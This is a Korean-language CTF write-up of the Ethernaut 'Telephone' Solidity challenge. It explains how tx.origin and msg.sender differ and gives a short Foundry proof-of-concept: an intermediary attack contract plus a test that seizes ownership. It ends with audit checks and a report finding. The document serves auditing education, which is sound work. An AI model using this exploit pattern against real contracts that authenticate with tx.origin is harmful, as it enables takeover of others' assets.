# Ethernaut Level 4: Telephone

> 한 줄 요약: **`tx.origin != msg.sender`라는 조건은 중간에 컨트랙트를 하나 끼우면 통과한다.**

## 목표
컨트랙트의 owner 되기

## 코드 (핵심)
```solidity
function changeOwner(address _owner) public {
    if (tx.origin != msg.sender) {
        owner = _owner;
    }
}
```

## 새 개념
| | 뜻 | 바뀌나? |
|---|---|---|
| `msg.sender` | **바로 앞에서** 나를 부른 자 | 호출 한 칸마다 바뀜 |
| `tx.origin` | 트랜잭션을 **처음 시작한 지갑(EOA)** | 끝까지 안 바뀜 |

## 생각 순서
1. 조건: 둘이 **다르면** owner를 인자 주소로 바꾼다.
2. 지갑이 직접 부르면? msg.sender = attacker, tx.origin = attacker → **같다** → false → 안 바뀜. (처음엔 "직접 부르면 될 것 같다"고 생각했다. 함정은 `!=`)
3. 지갑이 직접 부르면 둘은 **항상 같다.** 다르게 하려면 **중간에 컨트랙트**를 끼운다.
```
attacker 지갑 ──▶ TelephoneAttack ──▶ Telephone.changeOwner(attacker)
Telephone 안: msg.sender = TelephoneAttack, tx.origin = attacker → 다름 → owner = attacker
```

## PoC (Foundry, 공격 컨트랙트 직접 작성)
```solidity
contract TelephoneAttack {
    function attack(Telephone target, address newOwner) external {
        target.changeOwner(newOwner);
    }
}

function testAttackerBecomesOwner() public {
    TelephoneAttack att = new TelephoneAttack();
    vm.prank(attacker, attacker);        // msg.sender와 tx.origin 둘 다 attacker
    att.attack(level, attacker);
    assertEq(level.owner(), attacker);
}
```

## 감사 체크
- 인증에 `tx.origin`을 쓰지 않나? → 피싱 컨트랙트를 한 번 부르게 만들면 피해자의 tx.origin을 그대로 쓴다.
- "EOA만 부를 수 있게" 하려는 `tx.origin == msg.sender` 같은 검사도 의도대로인지 확인.

## 리포트 한 줄
**[H-1] `Telephone::changeOwner` only checks `tx.origin != msg.sender`, so any contract in the middle of a call can make anyone the owner**
